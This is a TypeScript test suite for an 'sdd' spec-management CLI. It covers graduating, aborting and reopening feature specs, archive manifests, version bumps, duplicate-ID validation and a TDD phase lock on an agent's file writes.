      if (cmd[0] === "git" && cmd[1] === "rev-parse" && cmd[2] === "HEAD") {
        return { exitCode: 0, stdout: "deadbeef\n", stderr: "", truncated: false };
      }
      return { exitCode: 1, stdout: "", stderr: "unexpected command", truncated: false };
    },
  };

  function setupCompleteDemoFeature(root: string): string {
    const featureDir = path.join(root, ".scratch", "demo");
    fs.mkdirSync(path.join(featureDir, "issues"), { recursive: true });
    fs.mkdirSync(path.join(featureDir, "tickets"), { recursive: true });
    fs.mkdirSync(path.join(featureDir, "dossiers"), { recursive: true });

    fs.writeFileSync(
      path.join(featureDir, "spec.draft.md"),
      [
        "---",
        "id: demo",
        "title: Demo Feature",
        "status: draft",
        "---",
        "# Draft Spec: Demo Feature",
        "",
        "- **Status**: draft",
        "",
        "## Overview",
        "Demo body.",
        "",
      ].join("\n"),
    );
    fs.writeFileSync(
      path.join(featureDir, "issues", "RKB-01.md"),
      "---\nid: RKB-01\nticket_role: architecture\nstatus: resolved\napproved_dossiers:\n  - TECH-01\n---\n# Issue\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: resolved\nscope_paths:\n  - src/app.ts\n---\nScenario: Happy path\n  Given X\n  Then Y\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "dossiers", "TECH-01.md"),
      "---\nid: TECH-01\nstatus: accepted\n---\n# Tech Dossier\n",
    );
    return featureDir;
  }

  test("graduate fails (E_VALIDATION, exit 1) and preserves .scratch/demo/ if spec.draft.md is missing or any issue/ticket is unresolved", async () => {
    const root1 = makeTempDir();
    const featureDir1 = setupCompleteDemoFeature(root1);
    fs.rmSync(path.join(featureDir1, "spec.draft.md"));

    const missingSpecEnv = await runGraduate(root1, "demo", mockGitRunner);
    expect(missingSpecEnv.ok).toBe(false);
    expect(missingSpecEnv.exit_code).toBe(1);
    expect(missingSpecEnv.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(fs.existsSync(featureDir1)).toBe(true);

    const root2 = makeTempDir();
    const featureDir2 = setupCompleteDemoFeature(root2);
    fs.writeFileSync(
      path.join(featureDir2, "tickets", "RKB-02.md"),
      "---\nid: RKB-02\nticket_role: implementation\nstatus: open\nscope_paths:\n  - src/app.ts\n---\nScenario: Happy path\n",
    );

    const unresolvedEnv = await runGraduate(root2, "demo", mockGitRunner);
    expect(unresolvedEnv.ok).toBe(false);
    expect(unresolvedEnv.exit_code).toBe(1);
    expect(unresolvedEnv.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(fs.existsSync(featureDir2)).toBe(true);
  });

  test("graduate promotes spec.draft.md -> docs/specs/demo/spec.md (1.0.0 then 1.0.1), copies dossiers/, archives issues/+tickets/, and removes .scratch/demo/", async () => {
    const root = makeTempDir();
    const featureDir1 = setupCompleteDemoFeature(root);
    const today = new Date().toISOString().slice(0, 10);

    const env1 = await runGraduate(root, "demo", mockGitRunner);
    expect(env1.ok).toBe(true);
    expect(env1.exit_code).toBe(0);
    expect(env1.command).toBe("sdd graduate");
    expect(env1.data?.feature).toBe("demo");
    expect(env1.data?.version).toBe("1.0.0");
    expect(env1.data?.verified_commit).toBe("deadbeef");
    expect(env1.data?.dossiers_copied).toBe(1);

    const livingSpecPath = path.join(root, "docs", "specs", "demo", "spec.md");
    expect(fs.existsSync(livingSpecPath)).toBe(true);
    const livingSpecRaw1 = fs.readFileSync(livingSpecPath, "utf-8");
    expect(livingSpecRaw1).toContain("status: living");
    expect(livingSpecRaw1).toContain("version: 1.0.0");
    expect(livingSpecRaw1).toContain("verified_commit: deadbeef");
    expect(livingSpecRaw1).toContain("# Living Spec: Demo Feature");
    expect(livingSpecRaw1).toContain("- **Status**: living");
    expect(livingSpecRaw1).not.toContain("# Draft Spec:");
    expect(livingSpecRaw1).not.toContain("- **Status**: draft");

    expect(fs.existsSync(path.join(root, "docs", "specs", "demo", "dossiers", "TECH-01.md"))).toBe(
      true,
    );

    const archiveDir1 = path.join(root, "docs", "archive", `${today}-demo`);
    expect(fs.existsSync(path.join(archiveDir1, "issues", "RKB-01.md"))).toBe(true);
    expect(fs.existsSync(path.join(archiveDir1, "tickets", "RKB-02.md"))).toBe(true);
    const manifest1 = JSON.parse(
      fs.readFileSync(path.join(archiveDir1, "archive-manifest.json"), "utf-8"),
    );
    expect(manifest1.status).toBe("graduated");
    expect(manifest1.git_commit).toBe("deadbeef");
    expect(fs.existsSync(featureDir1)).toBe(false);

    // Second run bumps patch version to 1.0.1 and creates collision-safe archive -2
    const featureDir2 = setupCompleteDemoFeature(root);
    const env2 = await runGraduate(root, "demo", mockGitRunner);
    expect(env2.ok).toBe(true);
    expect(env2.data?.version).toBe("1.0.1");
    expect(fs.readFileSync(livingSpecPath, "utf-8")).toContain("version: 1.0.1");
    expect(
      fs.existsSync(path.join(root, "docs", "archive", `${today}-demo-2`, "archive-manifest.json")),
    ).toBe(true);
    expect(fs.existsSync(featureDir2)).toBe(false);
  });

  test("graduate preserves .scratch/demo/ intact if writing docs/specs/demo/spec.md fails", async () => {
    const root = makeTempDir();
    const featureDir = setupCompleteDemoFeature(root);

    // Pre-create docs/specs/demo/spec.md as a directory so writing spec.md fails with EISDIR
    fs.mkdirSync(path.join(root, "docs", "specs", "demo", "spec.md"), { recursive: true });

    const env = await runGraduate(root, "demo", mockGitRunner);
    expect(env.ok).toBe(false);
    expect(env.exit_code).toBe(1);
    expect(env.errors[0]?.code).toBe(ERROR_CODES.E_IO);
    expect(fs.existsSync(featureDir)).toBe(true);
    expect(fs.existsSync(path.join(featureDir, "spec.draft.md"))).toBe(true);
  });

  test("abort fails with E_VALIDATION on missing staging and E_IO on archive write failure (preserving staging)", async () => {
    const root1 = makeTempDir();
    const missingEnv = await runAbort(root1, "nonexistent", "cancelled", mockGitRunner);
    expect(missingEnv.ok).toBe(false);
    expect(missingEnv.exit_code).toBe(1);
    expect(missingEnv.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);

    const root2 = makeTempDir();
    const featureDir = setupCompleteDemoFeature(root2);
    fs.mkdirSync(path.join(root2, "docs"), { recursive: true });
    // Pre-create docs/archive as a file so mkdirSync(archiveDir, { recursive: true }) fails
    fs.writeFileSync(path.join(root2, "docs", "archive"), "not-a-dir", "utf-8");

    const ioFailEnv = await runAbort(root2, "demo", "cancelled", mockGitRunner);
    expect(ioFailEnv.ok).toBe(false);
    expect(ioFailEnv.exit_code).toBe(1);
    expect(ioFailEnv.errors[0]?.code).toBe(ERROR_CODES.E_IO);
    expect(fs.existsSync(featureDir)).toBe(true);
    expect(fs.existsSync(path.join(featureDir, "spec.draft.md"))).toBe(true);
  });

  test("abort archives .scratch/demo/ twice on the same day into docs/archive/<date>-demo and -2, then removes .scratch/demo/", async () => {
    const root = makeTempDir();
    const today = new Date().toISOString().slice(0, 10);

    const featureDir1 = setupCompleteDemoFeature(root);
    const env1 = await runAbort(root, "demo", "superseded", mockGitRunner);
    expect(env1.ok).toBe(true);
    expect(env1.exit_code).toBe(0);
    expect(env1.command).toBe("sdd abort");
    expect(env1.data?.reason).toBe("superseded");
    expect(fs.existsSync(featureDir1)).toBe(false);

    const archiveDir1 = path.join(root, "docs", "archive", `${today}-demo`);
    const manifest1 = JSON.parse(
      fs.readFileSync(path.join(archiveDir1, "archive-manifest.json"), "utf-8"),
    );
    expect(manifest1.status).toBe("aborted");
    expect(manifest1.reason).toBe("superseded");
    expect(manifest1.git_commit).toBe("deadbeef");
    expect(fs.existsSync(path.join(archiveDir1, "spec.draft.md"))).toBe(true);

    const featureDir2 = setupCompleteDemoFeature(root);
    const env2 = await runAbort(root, "demo", "cancelled again", mockGitRunner);
    expect(env2.ok).toBe(true);
    expect(fs.existsSync(featureDir2)).toBe(false);
    const archiveDir2 = path.join(root, "docs", "archive", `${today}-demo-2`);
    const manifest2 = JSON.parse(
      fs.readFileSync(path.join(archiveDir2, "archive-manifest.json"), "utf-8"),
    );
    expect(manifest2.status).toBe("aborted");
    expect(manifest2.reason).toBe("cancelled again");
  });

  test("CLI subprocess tests for graduate and abort (plus missing/invalid --feature exiting 2 E_USAGE)", async () => {
    const root = makeTempDir();
    setupCompleteDemoFeature(root);

    const gradRes = await runCliSubprocess([
      "graduate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--json",
    ]);
    expect(gradRes.exitCode).toBe(0);
    const gradEnv = JSON.parse(gradRes.stdout);
    expect(gradEnv.ok).toBe(true);
    expect(gradEnv.command).toBe("sdd graduate");
    expect(gradEnv.data.version).toBe("1.0.0");

    setupCompleteDemoFeature(root);
    const abortRes = await runCliSubprocess([
      "abort",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--reason",
      "cancelled",
      "--json",
    ]);
    expect(abortRes.exitCode).toBe(0);
    const abortEnv = JSON.parse(abortRes.stdout);
    expect(abortEnv.ok).toBe(true);
    expect(abortEnv.command).toBe("sdd abort");
    expect(abortEnv.data.reason).toBe("cancelled");

    const missingGrad = await runCliSubprocess(["graduate", "--repo-root", root, "--json"]);
    expect(missingGrad.exitCode).toBe(2);
    expect(JSON.parse(missingGrad.stdout).errors[0]?.code).toBe("E_USAGE");

    const invalidAbort = await runCliSubprocess([
      "abort",
      "--repo-root",
      root,
      "--feature",
      "../bad",
      "--json",
    ]);
    expect(invalidAbort.exitCode).toBe(2);
    expect(JSON.parse(invalidAbort.stdout).errors[0]?.code).toBe("E_USAGE");
  });
});

describe("Slice A: envelope hint & executeCli help payload", () => {
  test("executeCli serializes CliCodedError.hint when present and omits when absent", async () => {
    const out1: string[] = [];
    const env1 = await executeCli(
      "sdd test",
      [],
      async () => {
        throw new CliCodedError(ERROR_CODES.E_VALIDATION, "bad input", {
          path: "foo.md",
          hint: "fix foo.md",
        });
      },
      (t) => out1.push(t),
    );
    expect(env1.ok).toBe(false);
    expect(env1.errors[0]?.hint).toBe("fix foo.md");
    expect(JSON.parse(out1.join("")).errors[0]?.hint).toBe("fix foo.md");

    const out2: string[] = [];
    const env2 = await executeCli(
      "sdd test",
      [],
      async () => {
        throw new CliCodedError(ERROR_CODES.E_VALIDATION, "no hint");
      },
      (t) => out2.push(t),
    );
    expect("hint" in env2.errors[0]!).toBe(false);
  });

  test("executeCli --help returns compact { usage, flags, examples } prefixed with mise x bun", async () => {
    const out: string[] = [];
    const env = await executeCli<Record<string, unknown>>(
      "sdd frontier",
      ["--help"],
      async () => {
        throw new Error("should not run handler");
      },
      (t) => out.push(t),
    );
    expect(env.ok).toBe(true);
    expect(env.data).toBeDefined();
    expect(env.data?.help).toBeUndefined();
    expect(String(env.data?.usage)).toContain(
      "mise x bun -- bun .agents/scripts/sdd/cli.ts",
    );
    expect(Array.isArray(env.data?.flags)).toBe(true);
    expect(Array.isArray(env.data?.examples)).toBe(true);
    expect((env.data?.examples as string[])[0]).toContain(
      "mise x bun -- bun .agents/scripts/sdd/cli.ts",
    );
  });
});

describe("Slice A: reopen & hardened graduate", () => {
  const mockGitRunner: CommandRunner = {
    async run(cmd) {
      if (cmd[0] === "git" && cmd[1] === "rev-parse" && cmd[2] === "HEAD") {
        return { exitCode: 0, stdout: "cafebabe\n", stderr: "", truncated: false };
      }
      return { exitCode: 1, stdout: "", stderr: "unexpected command", truncated: false };
    },
  };

  function setupLivingSpec(root: string, slug = "demo", version = "1.2.3"): string {
    const specDir = path.join(root, "docs", "specs", slug);
    fs.mkdirSync(specDir, { recursive: true });
    const specPath = path.join(specDir, "spec.md");
    fs.writeFileSync(
      specPath,
      [
        "---",
        `id: ${slug}`,
        "title: Demo Feature",
        "status: living",
        `version: ${version}`,
        "verified_commit: deadbeef",
        "last_updated: 2026-01-01",
        "---",
        "# Living Spec: Demo Feature",
        "",
        "- **Status**: living",
        "",
        "## Overview",
        "Original body.",
        "",
      ].join("\n"),
    );
    return specPath;
  }

  test("runReopen fails with E_VALIDATION when docs/specs/<slug>/spec.md is missing", () => {
    const root = makeTempDir();
    const env = runReopen(root, "missing");
    expect(env.ok).toBe(false);
    expect(env.exit_code).toBe(1);
    expect(env.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
  });

  test("runReopen creates .scratch/<slug>/spec.draft.md with base_sha256, bumps version, converts headings, and fails closed without --force", () => {
    const root = makeTempDir();
    const specPath = setupLivingSpec(root, "demo", "1.2.3");
    const expectedSha = new Bun.CryptoHasher("sha256")
      .update(fs.readFileSync(specPath))
      .digest("hex");

    const env = runReopen(root, "demo", { bump: "minor" });
    expect(env.ok).toBe(true);
    expect(env.command).toBe("sdd reopen");
    expect(env.data?.feature).toBe("demo");
    expect(env.data?.base_version).toBe("1.2.3");
    expect(env.data?.base_sha256).toBe(expectedSha);
    expect(env.data?.target_version).toBe("1.3.0");
    expect(env.data?.bump).toBe("minor");
    expect(Array.isArray(env.data?.next_steps)).toBe(true);

    const draftPath = path.join(root, ".scratch", "demo", "spec.draft.md");
    expect(fs.existsSync(draftPath)).toBe(true);
    const draftRaw = fs.readFileSync(draftPath, "utf-8");
    expect(draftRaw).toContain("status: draft");
    expect(draftRaw).toContain("version: 1.3.0");
    expect(draftRaw).toContain("base_version: 1.2.3");
    expect(draftRaw).toContain(`base_sha256: ${expectedSha}`);
    expect(draftRaw).toContain("# Draft Spec: Demo Feature");
    expect(draftRaw).toContain("- **Status**: draft");
    expect(fs.existsSync(path.join(root, ".scratch", "demo", "issues"))).toBe(true);
    expect(fs.existsSync(path.join(root, ".scratch", "demo", "tickets"))).toBe(true);
    expect(fs.existsSync(path.join(root, ".scratch", "demo", "dossiers"))).toBe(true);

    // Calling again without force fails closed
    const conflict = runReopen(root, "demo");
    expect(conflict.ok).toBe(false);
    expect(conflict.exit_code).toBe(1);
    expect(conflict.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);

    // With force=true and bump=major succeeds
    const forced = runReopen(root, "demo", { bump: "major", force: true });
    expect(forced.ok).toBe(true);
    expect(forced.data?.target_version).toBe("2.0.0");
  });

  test("runGraduate detects base_sha256 drift, preserves staging, and succeeds with --force or clean base", async () => {
    const root = makeTempDir();
    const specPath = setupLivingSpec(root, "demo", "1.0.0");
    const reopenEnv = runReopen(root, "demo", { bump: "minor" });
    expect(reopenEnv.ok).toBe(true);

    // Simulate concurrent edit to living spec -> drift!
    fs.appendFileSync(specPath, "\nConcurrent change.\n", "utf-8");

    const drifted = await runGraduate(root, "demo", mockGitRunner, { bump: "minor" });
    expect(drifted.ok).toBe(false);
    expect(drifted.exit_code).toBe(1);
    expect(drifted.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(drifted.errors[0]?.hint).toContain("reopen");
    expect(fs.existsSync(path.join(root, ".scratch", "demo", "spec.draft.md"))).toBe(true);

    // With force=true, graduate succeeds, archives previous spec & draft, strips base_* keys
    const forced = await runGraduate(root, "demo", mockGitRunner, {
      bump: "minor",
      force: true,
    });
    expect(forced.ok).toBe(true);
    expect(forced.data?.version).toBe("1.1.0");
    expect(forced.data?.previous_version).toBe("1.0.0");
    expect(forced.data?.previous_spec_archive).toContain("spec.v1.0.0.md");
    expect(Array.isArray(forced.data?.next_steps)).toBe(true);

    const livingRaw = fs.readFileSync(specPath, "utf-8");
    expect(livingRaw).toContain("version: 1.1.0");
    expect(livingRaw).not.toContain("base_sha256");
    expect(livingRaw).not.toContain("base_version");

    const archiveDir = path.join(root, forced.data!.archive_dir);
    expect(fs.existsSync(path.join(archiveDir, "spec.v1.0.0.md"))).toBe(true);
    expect(fs.existsSync(path.join(archiveDir, "spec.draft.md"))).toBe(true);
    const manifest = JSON.parse(
      fs.readFileSync(path.join(archiveDir, "archive-manifest.json"), "utf-8"),
    );
    expect(manifest.previous_version).toBe("1.0.0");
    expect(typeof manifest.previous_sha256).toBe("string");
    expect(manifest.previous_sha256.length).toBe(64);
  });

  test("runGraduate includes actionable hint for unresolved item status", async () => {
    const root = makeTempDir();
    const featureDir = path.join(root, ".scratch", "demo");
    fs.mkdirSync(path.join(featureDir, "tickets"), { recursive: true });
    fs.writeFileSync(
      path.join(featureDir, "spec.draft.md"),
      "---\nid: demo\nstatus: draft\n---\n# Draft Spec: Demo\n",
    );
    fs.writeFileSync(
      path.join(featureDir, "tickets", "T-01.md"),
      "---\nid: T-01\nticket_role: implementation\nstatus: done\nscope_paths:\n  - a.ts\n---\nScenario: x\n",
    );
    const env = await runGraduate(root, "demo", mockGitRunner);
    expect(env.ok).toBe(false);
    expect(env.errors[0]?.hint).toContain("resolved");
  });

  test("CLI subprocess for reopen and graduate --bump/--force plus invalid --bump exit 2", async () => {
    const root = makeTempDir();
    setupLivingSpec(root, "demo", "1.0.0");

    const badBump = await runCliSubprocess([
      "reopen",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--bump",
      "huge",
      "--json",
    ]);
    expect(badBump.exitCode).toBe(2);
    expect(JSON.parse(badBump.stdout).errors[0]?.code).toBe("E_USAGE");

    const reopenRes = await runCliSubprocess([
      "reopen",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--bump",
      "patch",
      "--json",
    ]);
    expect(reopenRes.exitCode).toBe(0);
    expect(JSON.parse(reopenRes.stdout).data?.target_version).toBe("1.0.1");

    const gradRes = await runCliSubprocess([
      "graduate",
      "--repo-root",
      root,
      "--feature",
      "demo",
      "--bump",
      "major",
      "--json",
    ]);
    expect(gradRes.exitCode).toBe(0);
    expect(JSON.parse(gradRes.stdout).data?.version).toBe("2.0.0");
  });
});

describe("Slice A: multi-home frontier, validate warnings & duplicate IDs, agent hints", () => {
  test("runFrontier falls back to docs/specs/<slug>/, includes next_steps when complete, hints when missing, and rejects duplicate IDs across both homes", () => {
    const root = makeTempDir();

    // Missing both -> hint
    const missing = runFrontier(root, "ghost");
    expect(missing.ok).toBe(false);
    expect(missing.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(missing.errors[0]?.path).toBe(".scratch/ghost");
    expect(missing.errors[0]?.hint).toContain("reopen");

    // Living spec with resolved ticket -> fallback works and includes next_steps
    const livingTicketsDir = path.join(root, "docs", "specs", "alpha", "tickets");
    fs.mkdirSync(livingTicketsDir, { recursive: true });
    fs.writeFileSync(
      path.join(livingTicketsDir, "T-1.md"),
      "---\nid: T-1\nticket_role: implementation\nstatus: resolved\nscope_paths:\n  - a.ts\n---\nScenario: s\n",
    );
    const livingRes = runFrontier(root, "alpha");
    expect(livingRes.ok).toBe(true);
    expect(livingRes.data?.active_phase).toBe("complete");
    expect(Array.isArray(livingRes.data?.next_steps)).toBe(true);

    // Both homes exist with colliding ID T-1 -> E_VALIDATION
    const scratchTicketsDir = path.join(root, ".scratch", "alpha", "tickets");
    fs.mkdirSync(scratchTicketsDir, { recursive: true });
    fs.writeFileSync(
      path.join(scratchTicketsDir, "T-1.md"),
      "---\nid: T-1\nticket_role: implementation\nstatus: open\nscope_paths:\n  - a.ts\n---\nScenario: s\n",
    );
    const dupRes = runFrontier(root, "alpha");
    expect(dupRes.ok).toBe(false);
    expect(dupRes.errors[0]?.code).toBe(ERROR_CODES.E_VALIDATION);
    expect(dupRes.errors[0]?.message).toContain("T-1");
  });

  test("runLocalValidate detects cross-home duplicate IDs and emits non-blocking warnings for living specs", () => {
    const root = makeTempDir();
    const livingDir = path.join(root, "docs", "specs", "beta");
    fs.mkdirSync(path.join(livingDir, "tickets"), { recursive: true });
    fs.writeFileSync(
      path.join(livingDir, "spec.md"),
      "---\nid: beta\nstatus: living\n---\n# Living Spec: Beta\n",
    );
    fs.writeFileSync(
      path.join(livingDir, "tickets", "B-1.md"),
      "---\nid: B-1\nticket_role: implementation\nstatus: open\nscope_paths:\n  - b.ts\n---\nScenario: s\n",
    );

    const warnRes = runLocalValidate(root);
    expect(warnRes.ok).toBe(true);
    expect(warnRes.data?.warnings.some((w) => w.includes("last_updated"))).toBe(true);
    expect(warnRes.data?.warnings.some((w) => w.includes("verified_commit"))).toBe(true);
    expect(warnRes.data?.warnings.some((w) => w.includes("B-1") || w.includes("resolved"))).toBe(
      true,
    );

    // Add duplicate B-1 in .scratch/beta/tickets/
    fs.mkdirSync(path.join(root, ".scratch", "beta", "tickets"), { recursive: true });
    fs.writeFileSync(
      path.join(root, ".scratch", "beta", "tickets", "B-1.md"),
      "---\nid: B-1\nticket_role: implementation\nstatus: open\nscope_paths:\n  - b.ts\n---\nScenario: s\n",
    );
    const dupRes = runLocalValidate(root);
    expect(dupRes.ok).toBe(false);
    expect(dupRes.errors.some((e) => e.message.includes("B-1"))).toBe(true);
  });

  test("GREEN test-file deny reason includes REFACTOR guidance and narrows hermes/tests helper globs", () => {
    const root = makeTempDir();
    fs.mkdirSync(path.join(root, ".agents"), { recursive: true });
    fs.writeFileSync(
      path.join(root, ".agents", "state.json"),
      JSON.stringify({
        execution_posture: {
          active_mode: "implementer",
          active_leases: [
            {
              role: "implementer",
              ticket_id: "T-1",
              scope_paths: ["hermes/**"],
              granted_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 60_000).toISOString(),
              tdd_phase: "GREEN",
            },
          ],
        },
      }),
    );

    // Existing test file test_foo.py -> denied with REFACTOR guidance
    const testDir = path.join(root, "hermes", "tests");
    fs.mkdirSync(testDir, { recursive: true });
    fs.writeFileSync(path.join(testDir, "test_foo.py"), "def test_ok(): pass\n");
    const denyRes = evaluateTddPhaseLock({
      call: normalizePreToolPayload(
        {
          tool_name: "write_file",
          arguments: { Path: "hermes/tests/test_foo.py", Content: "x" },
        },
        root,
      ),
      statePath: path.join(root, ".agents", "state.json"),
    });
    expect(denyRes?.decision).toBe("deny");
    expect(denyRes?.reason).toContain("REFACTOR");

    // Non-test helper file hermes/tests/helpers.py -> allowed in GREEN
    fs.writeFileSync(path.join(testDir, "helpers.py"), "VAL = 1\n");
    const allowHelper = evaluateTddPhaseLock({
      call: normalizePreToolPayload(
        {
          tool_name: "write_file",
          arguments: { Path: "hermes/tests/helpers.py", Content: "VAL = 2\n" },
        },
        root,
      ),
      statePath: path.join(root, ".agents", "state.json"),
    });
    expect(allowHelper).toBeNull();
  });

  test("runLeaseSetPhase RED->GREEN without evidence includes hint and runModeSet warns with active leases", async () => {
    const root = makeTempDir();
    fs.mkdirSync(path.join(root, ".agents"), { recursive: true });
    fs.writeFileSync(
      path.join(root, ".agents", "state.json"),
      JSON.stringify({
        execution_posture: {
          active_mode: "implementer",
          active_leases: [
            {
              role: "implementer",
              ticket_id: "T-1",
              scope_paths: ["src/**"],
              granted_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 60_000).toISOString(),
              tdd_phase: "RED",
            },
          ],
        },
      }),
    );

    const emptyTelemetryRunner: CommandRunner = {
      async run() {
        return {
          exitCode: 0,
          stdout: JSON.stringify({ ok: true, data: { red_evidence: [] } }),
          stderr: "",
          truncated: false,
        };
      },
    };
    const res = await runLeaseSetPhase(
      root,
      ["--lease", "T-1", "--phase", "GREEN"],
      emptyTelemetryRunner,
    );
    expect(res.ok).toBe(false);
    expect(res.errors[0]?.hint).toContain("--skip-red-check");

    const modeRes = await runCliSubprocess(["mode", "set", "standard", "--repo-root", root, "--json"]);
    expect(modeRes.exitCode).toBe(0);
    const modeEnv = JSON.parse(modeRes.stdout);
    expect(Array.isArray(modeEnv.warnings)).toBe(true);
    expect(modeEnv.warnings.length).toBeGreaterThan(0);
  });

  test("printUsage includes reopen and mise x bun prefix", async () => {
    const helpRes = await runCliSubprocess(["--help"]);
    expect(helpRes.exitCode).toBe(0);
    expect(helpRes.stdout).toContain("reopen");
    expect(helpRes.stdout).toContain("mise x bun -- bun .agents/scripts/sdd/cli.ts");
  });
});
